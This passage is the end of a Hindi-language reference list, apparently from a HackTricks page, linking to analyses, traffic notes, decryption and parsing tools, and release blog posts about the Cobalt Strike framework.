- [4] [Cobalt Strike मेटाडेटा एन्क्रिप्शन का Unit42 विश्लेषण](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Cobalt Strike ट्रैफ़िक पर SANS ISC डायरी](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: अनुवाद में खोया](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: BeaconGate के पार](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
